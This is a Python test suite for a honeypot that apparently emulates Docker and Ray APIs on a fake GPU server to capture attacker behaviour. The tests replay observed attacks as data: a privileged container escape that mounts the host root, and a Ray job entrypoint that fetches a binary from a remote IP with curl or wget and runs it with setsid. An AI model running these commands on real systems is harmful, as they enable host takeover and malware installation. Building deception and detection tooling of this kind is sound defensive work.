from __future__ import annotations

import gzip
import hashlib
import io
import json
import re
import socket
import struct
import sys
import tarfile
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request
from http.server import ThreadingHTTPServer
from pathlib import Path
from typing import Any
from unittest import mock

SCRIPTS_DIR = Path(__file__).resolve().parent
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import gpu_ai_beacon  # noqa: E402


def setUpModule() -> None:
    # The beacon's globals live in the shared veneer.beacon.state; start from import-time defaults
    # no matter which other test module (tests/test_stealth.py, ...) ran first.
    gpu_ai_beacon.state.reset()


def _make_docker_save_tar(
    repo_tags: list[str] | None = None,
    cmd: list[str] | None = None,
    env: list[str] | None = None,
    entrypoint: list[str] | None = None,
) -> tuple[bytes, bytes, int]:
    """Build a synthetic, benign docker-save tarball strictly in memory.

    Returns ``(tar_bytes, config_bytes, layer_tar_size)``.
    """
    layer_buf = io.BytesIO()
    with tarfile.open(fileobj=layer_buf, mode="w") as ltf:
        content = b"hello synthetic layer\n"
        info = tarfile.TarInfo(name="hello.txt")
        info.size = len(content)
        ltf.addfile(info, io.BytesIO(content))
    layer_bytes = layer_buf.getvalue()
    layer_sha = hashlib.sha256(layer_bytes).hexdigest()

    cfg_obj: dict[str, Any] = {
        "architecture": "amd64",
        "os": "linux",
        "created": "2026-12-01T12:00:00Z",
        "config": {
            "Env": env if env is not None else ["PATH=/usr/local/sbin:/usr/local/bin:/usr/bin:/bin", "APP_ENV=test"],
            "Cmd": cmd if cmd is not None else ["/bot"],
            "Entrypoint": entrypoint,
            "WorkingDir": "/app",
            "User": "",
            "Labels": {"org.example.test": "1"},
            "ExposedPorts": None,
            "Volumes": None,
        },
        "rootfs": {"type": "layers", "diff_ids": [f"sha256:{layer_sha}"]},
    }
    config_bytes = json.dumps(cfg_obj, separators=(",", ":")).encode()
    cfg_sha = hashlib.sha256(config_bytes).hexdigest()
    cfg_filename = f"{cfg_sha}.json"
    layer_filename = f"{layer_sha}/layer.tar"

    manifest = [
        {
            "Config": cfg_filename,
            "RepoTags": repo_tags if repo_tags is not None else ["testimg:latest"],
            "Layers": [layer_filename],
        }
    ]
    manifest_bytes = json.dumps(manifest).encode()

    tar_buf = io.BytesIO()
    with tarfile.open(fileobj=tar_buf, mode="w") as tf:
        for name, data in (
            ("manifest.json", manifest_bytes),
            (cfg_filename, config_bytes),
            (layer_filename, layer_bytes),
        ):
            ti = tarfile.TarInfo(name=name)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return tar_buf.getvalue(), config_bytes, len(layer_bytes)


class _HTTPTestMixin:
    def _request(
        self,
        base_url: str,
        method: str,
        path: str,
        body: bytes | None = None,
        headers: dict[str, str] | None = None,
    ) -> tuple[int, bytes, str]:
        req = urllib.request.Request(
            f"{base_url}{path}",
            data=body,
            headers=headers or {},
            method=method,
        )
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                return resp.status, resp.read(), resp.headers.get("Content-Type", "")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read(), exc.headers.get("Content-Type", "")


class TestDockerAPIHandler(unittest.TestCase, _HTTPTestMixin):
    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self._orig_log_path = gpu_ai_beacon._LOG_PATH
        gpu_ai_beacon._LOG_PATH = Path(self._tmpdir.name) / "ai_beacon.jsonl"

        gpu_ai_beacon._DOCKER_CONTAINERS.clear()
        gpu_ai_beacon._DOCKER_IMAGES.clear()
        gpu_ai_beacon._DOCKER_EXECS.clear()
        gpu_ai_beacon._DOCKER_PULLED_IMAGES.clear()
        gpu_ai_beacon._DOCKER_PULLED_IMAGES.update(
            {
                "nvcr.io/nvidia/vllm:24.09-py3",
                "nvcr.io/nvidia/k8s/dcgm-exporter:3.3.8",
            }
        )

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.DockerAPIHandler)
        self._server.daemon_threads = True
        self._thread = threading.Thread(
            target=self._server.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True
        )
        self._thread.start()
        port = self._server.server_address[1]
        self.base_url = f"http://127.0.0.1:{port}"

    def tearDown(self) -> None:
        self._server.shutdown()
        self._server.server_close()
        self._thread.join(timeout=2)
        gpu_ai_beacon._LOG_PATH = self._orig_log_path
        self._tmpdir.cleanup()

    def test_full_load_inspect_create_start_list_and_delete_flow(self) -> None:
        tar_bytes, config_bytes, layer_size = _make_docker_save_tar(
            repo_tags=["testimg:latest"],
            cmd=["/bot"],
        )
        expected_img_id = "sha256:" + hashlib.sha256(config_bytes).hexdigest()

        # 1. POST /images/load?quiet=1
        code, raw, ctype = self._request(
            self.base_url,
            "POST",
            "/images/load?quiet=1",
            body=tar_bytes,
            headers={"Content-Type": "application/x-tar"},
        )
        self.assertEqual(code, 200)
        self.assertIn("application/json", ctype)
        self.assertEqual(raw.decode(), '{"stream":"Loaded image: testimg:latest\\n"}\r\n')

        # Verify docker_image_load log fields
        events = [
            json.loads(line)
            for line in gpu_ai_beacon._LOG_PATH.read_text(encoding="utf-8").splitlines()
            if line.strip()
        ]
        load_ev = [e for e in events if e.get("event") == "docker_image_load"][-1]
        self.assertEqual(load_ev["repo_tags"], ["testimg:latest"])
        self.assertEqual(load_ev["image_id"], expected_img_id)
        self.assertEqual(load_ev["image_cmd"], ["/bot"])
        self.assertIn("APP_ENV=test", load_ev["image_env"])
        self.assertEqual(load_ev["size"], len(tar_bytes))

        # 2. GET /images/testimg:latest/json (and implicit :latest + prefix lookup)
        code, raw, _ = self._request(self.base_url, "GET", "/images/testimg:latest/json")
        self.assertEqual(code, 200)
        img_info = json.loads(raw)
        self.assertEqual(img_info["Id"], expected_img_id)
        self.assertEqual(img_info["RepoTags"], ["testimg:latest"])
        self.assertEqual(img_info["Size"], layer_size)
        self.assertEqual(img_info["Config"]["Cmd"], ["/bot"])
        self.assertEqual(img_info["RepoDigests"], [])

        code_implicit, raw_implicit, _ = self._request(self.base_url, "GET", "/images/testimg/json")
        self.assertEqual(code_implicit, 200)
        self.assertEqual(json.loads(raw_implicit)["Id"], expected_img_id)

        # 3. GET /images/json includes loaded image with real Id and epoch Created
        code, raw, _ = self._request(self.base_url, "GET", "/images/json")
        self.assertEqual(code, 200)
        imgs_list = json.loads(raw)
        matched = [i for i in imgs_list if i["Id"] == expected_img_id]
        self.assertEqual(len(matched), 1)
        self.assertIsInstance(matched[0]["Created"], int)
        self.assertEqual(matched[0]["Size"], layer_size)

        # 4. POST /containers/create?name=bot-run (omit Cmd to verify inheritance)
        create_body = json.dumps(
            {
                "Image": "testimg:latest",
                "Env": ["EXTRA=1"],
                "HostConfig": {"Binds": ["/dev/null:/etc/resolv.conf"]},
            }
        ).encode()
        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/containers/create?name=bot-run",
            body=create_body,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201)
        cid = json.loads(raw)["Id"]

        # 5. POST /containers/<id>/start
        code, _, _ = self._request(self.base_url, "POST", f"/containers/{cid}/start")
        self.assertEqual(code, 204)

        # 6. GET /containers/json?all=1
        code, raw, _ = self._request(self.base_url, "GET", "/containers/json?all=1")
        self.assertEqual(code, 200)
        containers = json.loads(raw)
        bot_entries = [c for c in containers if c["Id"] == cid]
        self.assertEqual(len(bot_entries), 1)
        self.assertEqual(bot_entries[0]["Names"], ["/bot-run"])
        self.assertEqual(bot_entries[0]["Image"], "testimg:latest")
        self.assertEqual(bot_entries[0]["ImageID"], expected_img_id)
        self.assertEqual(bot_entries[0]["Command"], "/bot")
        self.assertEqual(bot_entries[0]["State"], "running")
        self.assertTrue(bot_entries[0]["Status"].startswith("Up "))

        # 7. Inspect by name (and by prefix)
        code, raw, _ = self._request(self.base_url, "GET", "/containers/bot-run/json")
        self.assertEqual(code, 200)
        inspected = json.loads(raw)
        self.assertEqual(inspected["Id"], cid)
        self.assertEqual(inspected["Name"], "/bot-run")
        self.assertEqual(inspected["Image"], expected_img_id)
        self.assertEqual(inspected["Config"]["Image"], "testimg:latest")
        self.assertEqual(inspected["Config"]["Cmd"], ["/bot"])
        self.assertEqual(inspected["Config"]["WorkingDir"], "/app")
        self.assertIn("APP_ENV=test", inspected["Config"]["Env"])
        self.assertIn("EXTRA=1", inspected["Config"]["Env"])
        self.assertEqual(inspected["HostConfig"]["Binds"], ["/dev/null:/etc/resolv.conf"])
        self.assertEqual(inspected["State"]["Status"], "running")
        self.assertTrue(inspected["State"]["Running"])
        self.assertGreater(inspected["State"]["Pid"], 0)
        self.assertNotEqual(inspected["State"]["StartedAt"], "0001-01-01T00:00:00Z")

        # 8. DELETE by name removes container
        code, _, _ = self._request(self.base_url, "DELETE", "/containers/bot-run")
        self.assertEqual(code, 204)
        code, _, _ = self._request(self.base_url, "GET", "/containers/bot-run/json")
        self.assertEqual(code, 404)

    def test_container_name_conflict_returns_409(self) -> None:
        tar_bytes, _, _ = _make_docker_save_tar(repo_tags=["dupimg:latest"])
        code, _, _ = self._request(self.base_url, "POST", "/images/load", body=tar_bytes)
        self.assertEqual(code, 200)

        payload = json.dumps({"Image": "dupimg:latest"}).encode()
        code1, raw1, _ = self._request(
            self.base_url,
            "POST",
            "/containers/create?name=same-name",
            body=payload,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code1, 201)
        cid1 = json.loads(raw1)["Id"]

        code2, raw2, _ = self._request(
            self.base_url,
            "POST",
            "/containers/create?name=same-name",
            body=payload,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code2, 409)
        msg = json.loads(raw2)["message"]
        self.assertIn('"/same-name"', msg)
        self.assertIn(cid1, msg)

    def test_unknown_image_inspect_returns_404(self) -> None:
        code, raw, _ = self._request(self.base_url, "GET", "/images/nonexistent-img/json")
        self.assertEqual(code, 404)
        self.assertEqual(json.loads(raw)["message"], "No such image: nonexistent-img:latest")

    def test_builtin_image_with_slashes_url_decoded(self) -> None:
        encoded = urllib.parse.quote("nvcr.io/nvidia/vllm:24.09-py3", safe="")
        code, raw, _ = self._request(self.base_url, "GET", f"/images/{encoded}/json")
        self.assertEqual(code, 200)
        self.assertEqual(
            json.loads(raw)["Id"],
            "sha256:" + gpu_ai_beacon._seeded_hex("image:vllm"),
        )

    def test_unknown_container_returns_404(self) -> None:
        for method, path in (
            ("GET", "/containers/no-such-ctr/json"),
            ("GET", "/containers/no-such-ctr/logs"),
            ("POST", "/containers/no-such-ctr/start"),
            ("POST", "/containers/no-such-ctr/wait"),
            ("POST", "/containers/no-such-ctr/kill"),
            ("POST", "/containers/no-such-ctr/exec"),
            ("DELETE", "/containers/no-such-ctr"),
        ):
            code, raw, _ = self._request(self.base_url, method, path)
            self.assertEqual(code, 404, f"{method} {path} expected 404")
            self.assertEqual(json.loads(raw)["message"], "No such container: no-such-ctr")

    def test_unparseable_load_id_is_usable_for_create(self) -> None:
        garbage = b"not-a-tarball-either-0987654321"
        sha = hashlib.sha256(garbage).hexdigest()
        code, load_raw, _ = self._request(self.base_url, "POST", "/images/load", body=garbage)
        self.assertEqual(code, 200)
        self.assertEqual(
            load_raw.decode(), f'{{"stream":"Loaded image ID: sha256:{sha}\\n"}}\r\n'
        )
        code, raw, _ = self._request(self.base_url, "GET", f"/images/{sha[:12]}/json")
        self.assertEqual(code, 200)
        self.assertEqual(json.loads(raw)["Id"], f"sha256:{sha}")
        payload = json.dumps({"Image": sha[:12], "Cmd": ["/x"]}).encode()
        code, _, _ = self._request(
            self.base_url, "POST", "/containers/create", body=payload,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201)

    def test_builtin_containers_created_matches_status(self) -> None:
        code, raw, _ = self._request(self.base_url, "GET", "/containers/json")
        self.assertEqual(code, 200)
        by_name = {c["Names"][0]: c for c in json.loads(raw)}
        dcgm = by_name["/dcgm-exporter"]
        self.assertEqual(dcgm["Status"], "Up 12 days")
        self.assertAlmostEqual(dcgm["Created"], gpu_ai_beacon._DCGM_STARTED - 6, delta=2)
        code, raw, _ = self._request(self.base_url, "GET", "/containers/dcgm-exporter/json")
        self.assertTrue(json.loads(raw)["Created"].startswith(
            gpu_ai_beacon._utc_now_iso(gpu_ai_beacon._DCGM_STARTED - 6)[:16]))

    def test_human_duration_matches_docker(self) -> None:
        hd = gpu_ai_beacon._human_duration
        self.assertEqual(hd(0.4), "Less than a second")
        self.assertEqual(hd(12), "12 seconds")
        self.assertEqual(hd(90), "About a minute")
        self.assertEqual(hd(3600), "About an hour")
        self.assertEqual(hd(5 * 3600), "5 hours")
        self.assertEqual(hd(3 * 86400 + 4127), "3 days")
        self.assertEqual(hd(20 * 86400), "2 weeks")
        self.assertEqual(hd(90 * 86400), "3 months")

    def test_short_lived_shell_oneliner_exits_on_start(self) -> None:
        code, _, _ = self._request(
            self.base_url, "POST", "/images/create?fromImage=alpine&tag=latest"
        )
        self.assertEqual(code, 200)
        payload = json.dumps({"Image": "alpine:latest", "Cmd": ["sh", "-c", "id"]}).encode()
        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/containers/create?name=oneshot",
            body=payload,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201)
        cid = json.loads(raw)["Id"]

        code, _, _ = self._request(self.base_url, "POST", f"/containers/{cid}/start")
        self.assertEqual(code, 204)

        code, raw, _ = self._request(self.base_url, "GET", "/containers/oneshot/json")
        self.assertEqual(code, 200)
        self.assertEqual(json.loads(raw)["State"]["Status"], "exited")

        # Not in running-only list, present in all=1 list
        _, raw_run, _ = self._request(self.base_url, "GET", "/containers/json")
        self.assertFalse(any(c["Id"] == cid for c in json.loads(raw_run)))
        _, raw_all, _ = self._request(self.base_url, "GET", "/containers/json?all=1")
        self.assertTrue(any(c["Id"] == cid for c in json.loads(raw_all)))

    def test_observed_alpine_container_escape_sequence(self) -> None:
        code, _, _ = self._request(
            self.base_url, "POST", "/images/create?fromImage=alpine&tag=latest"
        )
        self.assertEqual(code, 200)

        create_payload = json.dumps(
            {
                "Image": "alpine:latest",
                "Cmd": ["/bin/sh", "-c", "sleep 120"],
                "HostConfig": {
                    "Privileged": True,
                    "Binds": ["/:/host"],
                    "PidMode": "host",
                },
            }
        ).encode()
        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/containers/create",
            body=create_payload,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201)
        cid = json.loads(raw)["Id"]

        code, _, _ = self._request(self.base_url, "POST", f"/containers/{cid}/start")
        self.assertEqual(code, 204)

        code, raw, _ = self._request(self.base_url, "GET", f"/containers/{cid}/json")
        self.assertEqual(code, 200)
        insp = json.loads(raw)
        self.assertEqual(insp["State"]["Status"], "running")
        self.assertTrue(insp["HostConfig"]["Privileged"])
        self.assertEqual(insp["HostConfig"]["PidMode"], "host")
        self.assertEqual(insp["HostConfig"]["CgroupnsMode"], "private")
        self.assertEqual(insp["HostConfig"]["NetworkMode"], "bridge")
        self.assertEqual(insp["HostConfig"]["Binds"], ["/:/host"])
        self.assertEqual(
            insp["Mounts"],
            [
                {
                    "Type": "bind",
                    "Source": "/",
                    "Destination": "/host",
                    "Mode": "",
                    "RW": True,
                    "Propagation": "rslave",
                }
            ],
        )

        exec_req = json.dumps(
            {
                "AttachStdout": True,
                "AttachStderr": True,
                "Cmd": ["/bin/sh", "-c", "ls -la /host 2>&1 | head -5; id"],
            }
        ).encode()
        code, raw, _ = self._request(
            self.base_url,
            "POST",
            f"/containers/{cid}/exec",
            body=exec_req,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201)
        exec_id = json.loads(raw)["Id"]

        code, raw, ctype = self._request(
            self.base_url,
            "POST",
            f"/exec/{exec_id}/start",
            body=json.dumps({"Detach": False, "Tty": True}).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 200)
        self.assertEqual(ctype, "application/vnd.docker.raw-stream")
        lines = raw.decode().splitlines()
        self.assertEqual(len(lines), 6)
        self.assertTrue(lines[0].startswith("total "))
        self.assertRegex(lines[1], r"^drwxr-xr-x\s+\d+ root\s{5}root\s+4096 .* \.$")
        self.assertRegex(lines[2], r"^drwxr-xr-x\s+1 root\s{5}root\s+4096 .* \.\.$")
        self.assertIn("bin -> usr/bin", lines[3])
        self.assertIn("boot", lines[4])
        self.assertEqual(
            lines[5],
            "uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)",
        )

        code, _, _ = self._request(self.base_url, "DELETE", f"/containers/{cid}")
        self.assertEqual(code, 204)

    def test_hostconfig_defaults_optional_fields_and_ro_mount(self) -> None:
        self._request(self.base_url, "POST", "/images/create?fromImage=alpine&tag=latest")
        payload = json.dumps(
            {
                "Image": "alpine:latest",
                "Cmd": ["/bin/sh", "-c", "sleep 60"],
                "HostConfig": {
                    "Binds": ["/etc:/mnt/etc:ro"],
                    "CapAdd": ["SYS_ADMIN"],
                    "SecurityOpt": ["apparmor=unconfined"],
                },
            }
        ).encode()
        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/containers/create",
            body=payload,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201)
        cid = json.loads(raw)["Id"]

        code, raw, _ = self._request(self.base_url, "GET", f"/containers/{cid}/json")
        self.assertEqual(code, 200)
        insp = json.loads(raw)
        self.assertFalse(insp["HostConfig"]["Privileged"])
        self.assertEqual(insp["HostConfig"]["PidMode"], "")
        self.assertEqual(insp["HostConfig"]["NetworkMode"], "bridge")
        self.assertEqual(insp["HostConfig"]["CgroupnsMode"], "private")
        self.assertEqual(insp["HostConfig"]["CapAdd"], ["SYS_ADMIN"])
        self.assertEqual(insp["HostConfig"]["SecurityOpt"], ["apparmor=unconfined"])
        self.assertEqual(
            insp["Mounts"],
            [
                {
                    "Type": "bind",
                    "Source": "/etc",
                    "Destination": "/mnt/etc",
                    "Mode": "ro",
                    "RW": False,
                    "Propagation": "rprivate",
                }
            ],
        )

    def test_ubuntu_image_uses_gnu_format_and_plain_root_id(self) -> None:
        payload = json.dumps(
            {
                "Image": "nvcr.io/nvidia/vllm:24.09-py3",
                "Cmd": ["/bin/sh", "-c", "sleep 120"],
                "HostConfig": {"Binds": ["/:/host"]},
            }
        ).encode()
        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/containers/create",
            body=payload,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201)
        cid = json.loads(raw)["Id"]
        self._request(self.base_url, "POST", f"/containers/{cid}/start")

        code, raw, _ = self._request(
            self.base_url,
            "POST",
            f"/containers/{cid}/exec",
            body=json.dumps(
                {"AttachStdout": True, "Cmd": ["/bin/sh", "-c", "ls -la /host | head -5; id; ps aux"]}
            ).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201)
        exec_id = json.loads(raw)["Id"]

        code, raw, _ = self._request(
            self.base_url,
            "POST",
            f"/exec/{exec_id}/start",
            body=json.dumps({"Detach": False, "Tty": True}).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 200)
        lines = raw.decode().splitlines()
        self.assertTrue(lines[0].startswith("total "))
        # GNU format has single space between root and root (not BusyBox's 8-char padded column)
        self.assertIn(" root root ", lines[1])
        self.assertEqual(lines[5], "uid=0(root) gid=0(root) groups=0(root)")
        self.assertEqual(
            lines[6],
            "USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND",
        )


class TestDockerOutputSynthesis(unittest.TestCase):
    def _make_ctr(
        self,
        *,
        image: str = "alpine:latest",
        pid_mode: str = "",
        binds: list[str] | None = None,
        cmd: list[str] | None = None,
        pid: int = 18420,
    ) -> dict[str, Any]:
        eff_binds = binds if binds is not None else ["/:/host"]
        return {
            "Id": "a" * 64,
            "Config": {
                "Image": image,
                "Cmd": cmd if cmd is not None else ["/bin/sh", "-c", "sleep 120"],
            },
            "HostConfig": {
                "Privileged": True,
                "PidMode": pid_mode,
                "Binds": eff_binds,
                "NetworkMode": "bridge",
                "CgroupnsMode": "private",
            },
            "Mounts": gpu_ai_beacon._binds_to_mounts(eff_binds),
            "State": {"Status": "running", "Running": True, "Pid": pid},
        }

    def test_cat_host_hostname_once_without_marker(self) -> None:
        ctr = self._make_ctr()
        out = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "cat /host/etc/hostname"], tty=True, container=ctr
        ).decode()
        self.assertEqual(out, f"{gpu_ai_beacon._PROFILE['hostname']}\n")
        self.assertNotIn("---HOST---", out)

        # Path traversal outside honeyfs/etc must produce no output
        trav = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "cat /host/etc/../../scripts/gpu_ai_beacon.py"], tty=True, container=ctr
        ).decode()
        self.assertEqual(trav, "")

    def test_legacy_echo_marker_probe(self) -> None:
        ctr = self._make_ctr()
        out = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "echo ---HOST---; cat /host/etc/hostname"], tty=True, container=ctr
        ).decode()
        self.assertEqual(out, f"---HOST---\n{gpu_ai_beacon._PROFILE['hostname']}\n")

    def test_ps_own_namespace_vs_host_pid_mode(self) -> None:
        own_ctr = self._make_ctr(pid_mode="")
        own_out = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "ps aux"], tty=True, container=own_ctr
        ).decode()
        own_lines = own_out.splitlines()
        self.assertEqual(own_lines[0], "PID   USER     TIME  COMMAND")
        self.assertEqual(own_lines[1], "    1 root      0:00 sleep 120")
        self.assertIn("ps aux", own_lines[-1])
        self.assertNotIn("/sbin/init", own_out)

        host_ctr = self._make_ctr(pid_mode="host", pid=22670)
        host_out = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "ps aux"], tty=True, container=host_ctr
        ).decode()
        host_lines = host_out.splitlines()
        self.assertEqual(host_lines[0], "PID   USER     TIME  COMMAND")
        self.assertIn("/sbin/init", host_lines[1])
        for expected in (
            "[kthreadd]",
            "sshd:",
            "/usr/bin/containerd",
            "/usr/bin/dockerd",
            "nvidia-persistenced",
            "nv-fabricmanager",
            "dcgm-exporter",
            "vllm.entrypoints.openai.api_server",
        ):
            self.assertIn(expected, host_out)
        self.assertIn("22670 root      0:00 sleep 120", host_out)

    def test_proc_cgroup_own_vs_host_pid_mode(self) -> None:
        own_ctr = self._make_ctr(pid_mode="")
        own_out = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "cat /proc/1/cgroup; cat /proc/self/cgroup"], tty=True, container=own_ctr
        ).decode()
        self.assertEqual(own_out, "0::/\n0::/\n")

        host_ctr = self._make_ctr(pid_mode="host")
        host_out = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "cat /proc/1/cgroup; cat /proc/self/cgroup"], tty=True, container=host_ctr
        ).decode()
        self.assertEqual(host_out, "0::/../../init.scope\n0::/\n")

    def test_chroot_switches_to_gnu_and_host_id(self) -> None:
        ctr = self._make_ctr(image="alpine:latest")
        out = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "chroot /host id; chroot /host ls -la / | head -3"], tty=True, container=ctr
        ).decode()
        lines = out.splitlines()
        self.assertEqual(lines[0], "uid=0(root) gid=0(root) groups=0(root)")
        self.assertTrue(lines[1].startswith("total "))
        self.assertIn(" root root ", lines[2])

    def test_pipes_redirection_and_recon_vars_in_segment_order(self) -> None:
        ctr = self._make_ctr()
        out = gpu_ai_beacon._synthesize_docker_logs(
            [
                "/bin/sh",
                "-c",
                "ls /host | grep '^b' | wc -l; echo hidden >/dev/null; H=$(hostname); echo $H; nproc",
            ],
            tty=True,
            container=ctr,
        ).decode()
        lines = out.splitlines()
        # A bridge-networked container's hostname is its short ID.
        self.assertEqual(lines, ["2", "a" * 12, "224"])

    def test_container_hostname_vs_host_network(self) -> None:
        ctr = self._make_ctr()
        cmd = ["/bin/sh", "-c", "hostname; cat /etc/hostname; uname -n; cat /host/etc/hostname"]
        out = gpu_ai_beacon._synthesize_docker_logs(cmd, tty=True, container=ctr).decode()
        host = gpu_ai_beacon._PROFILE["hostname"]
        self.assertEqual(out.splitlines(), ["a" * 12, "a" * 12, "a" * 12, host])
        ctr["HostConfig"]["NetworkMode"] = "host"
        out = gpu_ai_beacon._synthesize_docker_logs(cmd, tty=True, container=ctr).decode()
        self.assertEqual(out.splitlines(), [host, host, host, host])

    def test_ls_column_layout_matches_busybox_and_gnu(self) -> None:
        line_re = {
            # BusyBox: mode, nlink %4d, user/group %-8s, size %9d
            True: re.compile(r"^[dl-][rwxst-]{9} +\d+ root {5}root {5} +\d+ \w{3} [ \d]\d [ \d]\d[:\d]\d\d \S"),
            # GNU: two spaces after the mode, single-space user/group columns
            False: re.compile(r"^[dl-][rwxst-]{9}  +\d+ root root +\d+ \w{3} [ \d]\d [ \d]\d[:\d]\d\d \S"),
        }
        for image, busybox in (("alpine:latest", True), ("nvcr.io/nvidia/vllm:24.09-py3", False)):
            ctr = self._make_ctr(image=image)
            out = gpu_ai_beacon._synthesize_docker_logs(
                ["/bin/sh", "-c", "ls -la /host | head -4"], tty=True, container=ctr
            ).decode()
            lines = out.splitlines()
            self.assertEqual(len(lines), 4, out)
            for line in lines[1:]:
                self.assertRegex(line, line_re[busybox])
            # `..` of the mount point is the container's overlay root (nlink 1).
            self.assertRegex(lines[2], r"^drwxr-xr-x +1 root +root +4096 .* \.\.$")

    def test_free_follows_meminfo_layout(self) -> None:
        for image, label_w in (("alpine:latest", 7), ("nvcr.io/nvidia/vllm:24.09-py3", 8)):
            ctr = self._make_ctr(image=image)
            out = gpu_ai_beacon._synthesize_docker_logs(["free", "-m"], tty=True, container=ctr).decode()
            header, mem, swap = out.splitlines()
            self.assertEqual(header, " " * label_w + "".join(
                c.rjust(12) for c in ("total", "used", "free", "shared", "buff/cache", "available")))
            self.assertTrue(mem.startswith("Mem:"))
            self.assertTrue(swap.startswith("Swap:"))
            self.assertEqual(len(mem.split()), 7)

    def test_ps_ef_time_and_busybox_init(self) -> None:
        gnu = self._make_ctr(image="nvcr.io/nvidia/vllm:24.09-py3", pid_mode="host", pid=22670)
        out = gpu_ai_beacon._synthesize_docker_logs(["ps", "-ef"], tty=True, container=gnu).decode()
        self.assertRegex(out.splitlines()[1], r"^root +1 +0  0 \w{5} \?        00:00:42 /sbin/init$")
        self.assertIn("containerd-shim-runc-v2 -namespace moby -id " + "a" * 64, out)
        bb = self._make_ctr(pid_mode="host", pid=22670)
        out = gpu_ai_beacon._synthesize_docker_logs(["ps"], tty=True, container=bb).decode()
        self.assertEqual(out.splitlines()[1], "    1 root      0:42 {systemd} /sbin/init")

    def test_hostile_grep_pattern_is_literal(self) -> None:
        ctr = self._make_ctr()
        cmd = ["/bin/sh", "-c", "ls /host | grep '(a+)+$'; ls /host | grep -c x; echo ok"]
        out = gpu_ai_beacon._synthesize_docker_logs(cmd, tty=True, container=ctr).decode()
        self.assertTrue(out.endswith("ok\n"))


class TestRayHandler(unittest.TestCase, _HTTPTestMixin):
    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self._orig_log_path = gpu_ai_beacon._LOG_PATH
        gpu_ai_beacon._LOG_PATH = Path(self._tmpdir.name) / "ai_beacon.jsonl"

        gpu_ai_beacon._RAY_JOBS.clear()
        gpu_ai_beacon._RAY_JOB_COUNTER = 0

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.RayHandler)
        self._server.daemon_threads = True
        self._thread = threading.Thread(
            target=self._server.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True
        )
        self._thread.start()
        port = self._server.server_address[1]
        self.base_url = f"http://127.0.0.1:{port}"

    def tearDown(self) -> None:
        self._server.shutdown()
        self._server.server_close()
        self._thread.join(timeout=2)
        gpu_ai_beacon._LOG_PATH = self._orig_log_path
        self._tmpdir.cleanup()

    def test_curl_setsid_sleep_job_lifecycle_and_empty_logs(self) -> None:
        entrypoint = (
            "curl -fsSL -m 20 http://203.0.113.9/bins/x64 -o /tmp/.rx || "
            "wget -q -T 20 -O /tmp/.rx http://203.0.113.9/bins/x64; "
            "chmod +x /tmp/.rx; setsid /tmp/.rx ray >/dev/null 2>&1 & sleep 25"
        )
        t0 = 1_700_000_000.0
        clock = [t0]

        with mock.patch.object(gpu_ai_beacon.time, "time", side_effect=lambda: clock[0]):
            code, raw, _ = self._request(
                self.base_url,
                "POST",
                "/api/jobs/",
                body=json.dumps({"entrypoint": entrypoint}).encode(),
                headers={"Content-Type": "application/json"},
            )
            self.assertEqual(code, 200)
            sub = json.loads(raw)
            sid = sub["submission_id"]
            self.assertEqual(sub["job_id"], sid)

            # At +0.1s: PENDING
            clock[0] = t0 + 0.1
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            d_pend = json.loads(raw)
            self.assertEqual(d_pend["status"], "PENDING")
            self.assertIsNone(d_pend["job_id"])
            self.assertIsNone(d_pend["driver_info"])
            self.assertIsNone(d_pend["end_time"])
            self.assertIsNone(d_pend["driver_exit_code"])
            self.assertEqual(
                d_pend["message"],
                "Job has not started yet. It may be waiting for resources "
                "(CPUs, GPUs, memory, custom resources) to become available.",
            )
            self.assertEqual(len(d_pend["driver_node_id"]), 56)

            code, raw_logs, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}/logs")
            self.assertEqual(code, 200)
            self.assertEqual(json.loads(raw_logs)["logs"], "")

            # At +5s: RUNNING
            clock[0] = t0 + 5.0
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            d_run = json.loads(raw)
            self.assertEqual(d_run["status"], "RUNNING")
            self.assertEqual(d_run["message"], "Job is currently running.")
